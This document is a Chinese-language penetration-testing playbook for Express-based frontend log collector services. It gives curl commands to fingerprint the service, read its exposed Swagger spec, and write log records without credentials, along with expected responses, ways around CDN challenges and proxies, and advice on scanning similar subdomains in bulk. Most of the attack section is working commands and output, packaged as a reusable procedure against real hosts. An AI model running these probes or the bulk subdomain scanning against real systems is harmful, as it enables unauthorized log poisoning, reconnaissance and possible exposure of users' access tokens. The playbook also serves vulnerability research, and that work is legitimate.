# Express 前端日志收集器：匿名日志写入 + Swagger 全量接口暴露

## 前置条件
- 目标是自研「前端日志收集器」服务（Express 实现），子域命名常见 `collector<env>.<domain>` / `log<env>.<domain>` / `rum.<domain>`。
- 公网 443 可达；**零账号 / 零 Cookie / 零 Token**。
- 本机挂系统代理时必须 `curl --noproxy '*'`（python 用 `requests.Session().trust_env=False`），否则代理页会造出假 200 / 假 404 —— 本类第一误报源。
- 目标可能经 Cloudflare 前置，遇 `403 Attention Required!` 是 CDN 挑战而非漏洞结论，换非被墙出口 / 带浏览器 UA 重试。

## 0) 先判型：是不是独立 Express 服务（不是 SPA 回落）
```bash
HOST=collectordev.example.com
curl -sS -k --noproxy '*' -o root.html -w '%{http_code} %{size_download}\n' https://$HOST/
head -c 200 root.html
```
判据：返回 Express 默认错误页 `Cannot GET /`（HTTP 404），且 `/api` 也 404 —— 说明路由是显式注册的（`/api/logs/batchLog`、`/api-docs`），不是前端 SPA 的 catch-all 回落。

## 1) Swagger / OpenAPI 全量规范匿名可读
```bash
curl -sS -k --noproxy '*' -o apidocs.html -w '%{http_code} %{size_download}\n' https://$HOST/api-docs/
curl -sS -k --noproxy '*' -o swinit.js   -w '%{http_code} %{size_download}\n' https://$HOST/api-docs/swagger-ui-init.js
```
实测形态：`/api-docs/` → 200、`text/html`、`<title>Swagger UI</title>`；`swagger-ui-init.js` → 200、`text/javascript`，正文含：
```json
"swaggerDoc": {
  "openapi": "3.0.0",
  "info": {"title": "Frontend Log Collector API", "version": "1.0.0", "description": "前端日誌收集器 API 文檔"},
  "servers": [{"url": "http://localhost:3000", "description": "開發環境"}],
  "paths": {"/api/logs/batchLog": {"post": {...}}}
}
```
判据：
- 内容能解析出 `openapi` / `info.title` / `paths` 才算真暴露（只看 200 字节数会被 CDN/代理页骗）；
- `servers` 指向 `http://localhost:3000` 说明该实例直接把开发环境配置带到了公网，属配置未按环境覆盖的典型信号。

从规范里可直接拿到内部数据模型（下面字段名照抄即可构造合法请求）：

| 字段 | 类型 | 说明 |
|---|---|---|
| id | string | 识别码（客户端自造，服务端不校验唯一性） |
| namespace | string | 日志区域，**枚举可见内部命名空间：JGAMING / JAGGREGATOR** |
| level | string | 枚举 action / hook / performance / warn |
| descriptor | string | 日志阶段 |
| time | number | 时间戳（ms） |
| env | string | 环境标识 |
| data | object | 自由负载，规范里列出了 `accessToken`、`apiServer`、`event`、`gName`、`gameType`、`level`、`mType`、`uiversion`、`userAgent`、`userName`、`uniqueKey`、`message` |

注意：`data.accessToken` / `userName` / `userAgent` 是**收集器设计上要接收的客户凭据位**。这类服务一旦再出现读回面（列表/导出/查询），立刻升级为凭证泄露；本条目只证明写侧，不要外推。

## 2) 零凭据写入日志（核心 PoC）
```bash
curl -sS -k --noproxy '*' -i -X POST "https://$HOST/api/logs/batchLog" \
  -H 'Content-Type: application/json' \
  --data '[{"id":"probe-1","namespace":"JGAMING","level":"warn","descriptor":"probe","time":1700000000000,"env":"dev","data":{"message":{"probe":1},"userName":"probe","userAgent":"ua"}}]'
```
成功回显：
```
HTTP/2 201
access-control-allow-origin: *
content-type: application/json; charset=utf-8

{"success":true,"data":"1 has been created."}
```
总条数随数组长度变化（提交 N 条即 `"N has been created."`），可据此确认每条都真的落库。

对照组（证明没有统一鉴权中间件，请求真的进了业务层）：
```bash
curl -sS -k --noproxy '*' -X POST "https://$HOST/api/logs/batchLog" \
  -H 'Content-Type: application/json' --data '[]'
# → 201 {"success":true,"data":{}}
```

## 3) 周边面
```bash
curl -sS -k --noproxy '*' https://$HOST/health
# → 200 {"status":"ok","database":"connected"}   暴露后端 DB 存活状态
```

## 判据汇总（什么时候算成立 / 不成立）
成立：
1. `POST /api/logs/batchLog` 带合法 JSON 数组、**不带任何凭据** → 201 且 `success:true`、`data:"<N> has been created."`；
2. 响应头 `access-control-allow-origin: *`（任意 Origin 可跨域写入，浏览器端也能被利用）；
3. `/api-docs/swagger-ui-init.js` 能解析出完整 `swaggerDoc`。

不成立 / 常见失败原因：
| 现象 | 含义 |
|---|---|
| 401 / 403 | 有鉴权，本结论不成立 |
| 404 + `Cannot POST /api/logs/batchLog` | 路由不同（试 `/api/logs`、`/logs/batchLog`、`/api/log/batch`，或先从 Swagger 拿真实路径） |
| 200/201 但 body 是 HTML | SPA / CDN 回落或代理页，看 `content-type` 与 body 首字节 |
| 403 `Attention Required! | Cloudflare` | CDN 挑战，换出口 IP / 浏览器 UA，不是漏洞结论 |
| 400 `request body must be an array of logs` | 路由对了、只是 body 格式错，改为 JSON 数组 |

## 影响与边界（如实）
- 已证实：日志投毒 / 审计污染（可伪造 level=warn/action 等记录，污染风控与审计管线）、内部命名空间与数据模型泄露、CORS 全开放大浏览器侧写入面。
- 未证实：读回、查询、导出接口（本次未发现）、任何代码执行或服务器权限。
- 因此定级 medium；发现读回面（列表/导出/按 id 查询）时应立即重估为 high（日志里含 accessToken/userName）。

## 批量探测建议
同类子域往往成群出现（`collector<env>`、`log<env>`、`rum`、`report`）。先把候选子域按 `/api-docs/swagger-ui-init.js` 单请求定性（体积 >2KB 且含 `swaggerDoc` 即命中），再对命中者发 1 条测试日志，限速 ≤2 req/s，写入内容用唯一 probe id 便于事后区分。

## 免责与清理
写侧是持久化行为：探测时只写 1 条带 `probe` 标记的最小记录，不要批量灌入，也不要填真实 `accessToken`（那是别人的凭据）。